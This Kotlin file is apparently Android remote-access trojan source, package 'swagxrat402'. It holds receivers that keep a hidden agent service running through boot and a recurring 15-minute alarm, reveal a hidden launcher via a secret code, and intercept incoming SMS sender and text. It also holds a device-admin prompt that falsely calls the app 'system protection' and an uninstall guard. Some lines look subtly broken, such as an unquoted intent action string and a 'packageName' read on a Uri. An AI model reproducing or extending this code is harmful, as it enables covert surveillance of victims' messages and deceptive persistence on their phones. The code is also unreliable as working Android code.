package com.swagxrat402

import android.app.AlarmManager
import android.app.PendingIntent
import android.app.admin.DeviceAdminReceiver
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.SystemClock
import android.telephony.Telephony

internal fun startAgent(ctx: Context) {
    try {
        val i = Intent(ctx, AgentService::class.java)
        if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i) else ctx.startService(i)
    } catch (_: Exception) {
    }
}

class Boot : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        startAgent(ctx)
        val am = ctx.getSystemService(AlarmManager::class.java) ?: return
        val pi = PendingIntent.getBroadcast(
            ctx, 1, Intent(ctx, Alarm::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        am.setInexactRepeating(
            AlarmManager.ELAPSED_REALTIME_WAKEUP,
            SystemClock.elapsedRealtime() + 15 * 60_000L,
            15 * 60_000L, pi
        )
    }
}

class Alarm : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        startAgent(ctx)
    }
}

class SecretCode : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        try {
            val alias = ComponentName(ctx.packageName, "${ctx.packageName}.Launcher")
            ctx.packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {
        }
        try {
            ctx.startActivity(
                Intent(ctx, MainActivity::class.java)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            )
        } catch (_: Exception) {
        }
        startAgent(ctx)
    }
}

class Admin : DeviceAdminReceiver() {
    override fun onDisableRequested(context: Context, intent: Intent): CharSequence {
        return "Menonaktifkan ini mematikan perlindungan sistem. Lanjutkan?"
    }
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return
        try {
            val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
            val from = msgs.firstOrNull()?.originatingAddress ?: "?"
            val body = msgs.joinToString("") { it.messageBody ?: "" }
            Buffer.append(ctx, "sms_in", "$from|$body")
        } catch (_: Exception) {
        }
        startAgent(ctx)
    }
}

class UninstallGuard : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val action = intent.action
        if (action != android.intent.action.PACKAGE_REMOVED) return
        if (!intent.data?.let { it.packageName == ctx.packageName } == true) return
        // Jangan langsung restart — biar tidak infinite loop saat user konfirmasi hapus
        // Melainkan set flag biar AgentService tau untuk me-re-register receiver
        Prefs.setBool(ctx, "pending_uninstall", true)
        startAgent(ctx)
    }
}
